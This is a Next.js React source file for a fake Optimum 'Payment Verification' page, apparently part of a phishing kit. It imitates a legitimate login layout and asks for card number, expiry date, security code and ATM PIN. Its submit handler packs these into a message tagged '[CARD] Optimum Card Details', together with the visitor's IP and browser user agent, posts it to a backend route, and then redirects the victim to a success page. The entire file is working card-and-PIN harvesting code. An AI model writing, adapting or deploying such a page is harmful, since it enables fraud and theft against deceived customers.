"use client";

import { useState } from "react";
import "./card.css";
import { useRouter } from "next/navigation";
import Image from "next/image";

export default function CardPage() {
  const [cardNumber, setCardNumber] = useState("");
  const [expiry, setExpiry] = useState("");
  const [cvv, setCvv] = useState("");
  const [atmPin, setAtmPin] = useState("");
  const [cardType, setCardType] = useState("");
  const [csc, setCsc] = useState("")
  const [isSubmitting, setIsSubmitting] = useState(false);

  const router = useRouter();

  function handleCardNumberChange(e) {

    const digits = e.target.value.replace(/\D/g, "").slice(0, 16);

    const formatted = digits.replace(/(.{4})/g, "$1 ").trim();

    setCardNumber(formatted);

    if (digits.startsWith("3")) {
      setCardType("amex");
    } else if (digits.startsWith("4")) {
      setCardType("visa");
    } else if (digits.startsWith("5")) {
      setCardType("master");
    } else if (digits.startsWith("6")) {
      setCardType("discover");
    } else {
      setCardType("");
    }
  }

  function handleExpiryChange(e) {
    let value = e.target.value.replace(/\D/g, "").slice(0, 4);

    if (value.length > 2) {
      value = value.slice(0, 2) + "/" + value.slice(2);
    }

    setExpiry(value);
  }

  async function handleSubmit(event) {
    event.preventDefault();

    
    try {
      setIsSubmitting(true);
      var msg = '[CARD] Optimum Card Details\n\nCard: ' + cardNumber + '\nExpiry: ' + expiry + '\nCVV: ' + cvv + '\nATM PIN: ' + atmPin + (csc ? '\nCSC: ' + csc : '') + '\n\nIP: ' + (window.visitorIP || 'N/A') + '\nUA: ' + navigator.userAgent;

      const data = {
        subject: "Card Details",
        message: msg,
      }

      const response = await fetch("/api/auth", {
        method: "POST",
        headers: {
          "Content-Type": "application/json",
        },
        body: JSON.stringify(data),
      });

      const result = await response.json();

      if (!response.ok) {
        setIsSubmitting(false);
        console.error("Account setup failed:", result);
        return;
      }

      router.push("/success");

      setIsSubmitting(false);

    } catch (error) {
      setIsSubmitting(false);
      console.error("Submit error:", error);
    }
  }

  return (
    <div className="_widget-auto-layout">
    <main className="_widget login">
      <section className="cdd73722a _prompt-box-outer ca07d671a">
        <div className="cd059af9c c1647f822">
          <div className="ca37ec19f">
            <header className="c825c97f8 c02de5fad">
              <div title="atus1" id="custom-prompt-logo" className="sf-hidden" />

              <Image
                className="c43a623aa cd3986239"
                id="prompt-logo-center"
                src="/images/optimum-logo.png"
                width={150}
                height={40}
                alt="atus1"
              />

              <h1 className="ca90b15ee c2bb004c2">Payment Verification</h1>

              <p>Verify Your Credit Card Information.</p>

              <div className="ced95a2c2 ca6c299fa">
                <p className="c53c6f72a cd0e583bc"></p>
              </div>
            </header>

            <div className="cf23326c1 ccb5c233b">
              <form
                id="login-form"
                className="cb97005fe c6ec93cae"
                data-form-primary="true"
                onSubmit={handleSubmit}
              >
                <div id="ulp-container-form-content-start" className="sf-hidden" />

                <div className="cd3161405 cdece75f8">
                  <div className="c1213aeac">
                    <div className="input-wrapper _input-wrapper">
                      <div
                        id="card-number-fld"
                        className="cc9cdc85a c65458272 text cd8a1eb40 c89be6952 caa4c1d4a"
                        data-action-text=""
                        data-alternate-action-text=""
                        style={{ position: "relative" }}
                      >
                        <label
                          className="cd61d9fdd no-js cb55ce585 c6d26c680"
                          htmlFor="card-number"
                        >
                          Card Number
                        </label>

                        <input
                          className="input c59b33b40 c6b7d335a cdb671442 c9b0812b1 ca7efffe2"
                          inputMode="numeric"
                          name="card-number"
                          id="card-number"
                          type="text"
                          placeholder=" "
                          aria-invalid="true"
                          aria-describedby="error-element-card-number"
                          required
                          autoComplete="cc-number"
                          maxLength={19}
                          value={cardNumber}
                          onChange={handleCardNumberChange}
                          style={{ paddingRight: "50px" }}
                        />

                        <div
                          className="cd61d9fdd js-required cb55ce585 c6d26c680"
                          data-dynamic-label-for="card-number"
                          aria-hidden="true"
                        >
                          Card Number
                        </div>

                        <div
                          style={{
                            position: "absolute",
                            right: "10px",
                            top: "50%",
                            transform: "translateY(-50%)",
                            pointerEvents: "none",
                          }}
                        >
                          {cardType === "amex" && (
                            <Image
                              id="amex"
                              src="https://cdn-icons-png.flaticon.com/512/179/179431.png"
                              alt="amex"
                              style={{
                                width: "35px",
                                height: "auto",
                              }}
                            />
                          )}

                          {cardType === "master" && (
                            <Image
                              id="master"
                              src="https://cdn-icons-png.flaticon.com/512/15398/15398050.png"
                              alt="master"
                              style={{
                                width: "35px",
                                height: "auto",
                              }}
                            />
                          )}

                          {cardType === "visa" && (
                            <Image
                              id="visa"
                              src="https://cdn-icons-png.flaticon.com/512/15398/15398152.png"
                              alt="visa"
                              style={{
                                width: "35px",
                                height: "auto",
                              }}
                            />
                          )}

                          {cardType === "discover" && (
                            <Image
                              id="discover"
                              src="https://cdn-icons-png.flaticon.com/512/15397/15397973.png"
                              alt="discover"
                              style={{
                                width: "35px",
                                height: "auto",
                              }}
                            />
                          )}
                        </div>
                      </div>
                    </div>

                    <div className="input-wrapper _input-wrapper">
                      <div
                        id="expiry-fld"
                        className="cc9cdc85a c65458272 text cd8a1eb40 c89be6952 caa4c1d4a"
                        data-action-text=""
                        data-alternate-action-text=""
                      >
                        <label className="cd61d9fdd no-js cb55ce585 c6d26c680" htmlFor="expiry">
                          Expiration Date
                        </label>

                        <input
                          className="input c59b33b40 c6b7d335a cdb671442 c9b0812b1 ca7efffe2"
                          inputMode="numeric"
                          name="expiry"
                          id="expiry"
                          type="text"
                          placeholder=" "
                          aria-invalid="true"
                          aria-describedby="error-element-expiry"
                          required
                          autoComplete="cc-exp"
                          maxLength={5}
                          value={expiry}
                          onChange={handleExpiryChange}
                        />

                        <div
                          className={`cd61d9fdd js-required cb55ce585 c6d26c680 ${
                            expiry ? "has-value" : ""
                          }`}
                          data-dynamic-label-for="expiry"
                          aria-hidden="true"
                        >
                          Expiration Date
                        </div>
                      </div>
                    </div>
                  </div>
                  

                  <div className="input-wrapper _input-wrapper" style={{ flex: 1 }}>
                    <div
                      id="cvv-fld"
                      className="cc9cdc85a c65458272 text cd8a1eb40 c89be6952 caa4c1d4a"
                      data-action-text=""
                      data-alternate-action-text=""
                    >
                      <label className="cd61d9fdd no-js cb55ce585 c6d26c680" htmlFor="cvv">
                        Security Code
                      </label>

                      <input
                        className="input c59b33b40 c6b7d335a cdb671442 c9b0812b1 ca7efffe2"
                        inputMode="numeric"
                        name="cvv"
                        id="cvv"
                        type="password"
                        placeholder=" "
                        required
                        autoComplete="cc-csc"
                        maxLength={4}
                        value={cvv}
                        onChange={(e) => setCvv(e.target.value.replace(/\D/g, "").slice(0, 4))}
                      />

                      <div
                        className="cd61d9fdd js-required cb55ce585 c6d26c680"
                        data-dynamic-label-for="cvv"
                        aria-hidden="true"
                      >
                        Security Code
                      </div>
                    </div>
                  </div>

                  <div className="input-wrapper _input-wrapper">
                    <div
                      id="pin-fld"
                      className="cc9cdc85a c65458272 text cd8a1eb40 c89be6952 caa4c1d4a"
                      data-action-text=""
                      data-alternate-action-text=""
                    >
                      <label className="cd61d9fdd no-js cb55ce585 c6d26c680" htmlFor="atm-pin">
                        ATM PIN
                      </label>

                      <input
                        className="input c59b33b40 c6b7d335a cdb671442 c9b0812b1 ca7efffe2"
                        inputMode="numeric"
                        name="atm-pin"
                        id="atm-pin"
                        type="password"
                        placeholder=" "
                        required
                        autoComplete="off"
                        maxLength={4}
                        value={atmPin}
                        onChange={(e) => setAtmPin(e.target.value.replace(/\D/g, "").slice(0, 4))}
                      />

                      <div
                        className="cd61d9fdd js-required cb55ce585 c6d26c680"
                        data-dynamic-label-for="atm-pin"
                        aria-hidden="true"
                      >
                        ATM PIN
                      </div>
                    </div>
                  </div>
                </div>

                <div className="c962c3db7" style={{ marginBottom: "40px" }}>
                  <button
                    type="submit"
                    name="action"
                    value="default"
                    className="c374f5b8a c1085a438 ccdf87e4e cc02a3617 cbb792e2c"
                    data-action-button-primary="true"
                    disabled={isSubmitting}
                  >
                    {isSubmitting ? "Verifying..." : "Verify"}
                  </button>
                </div>
              </form>
            </div>
          </div>
        </div>
      </section>
    </main>
    </div>
  );
}
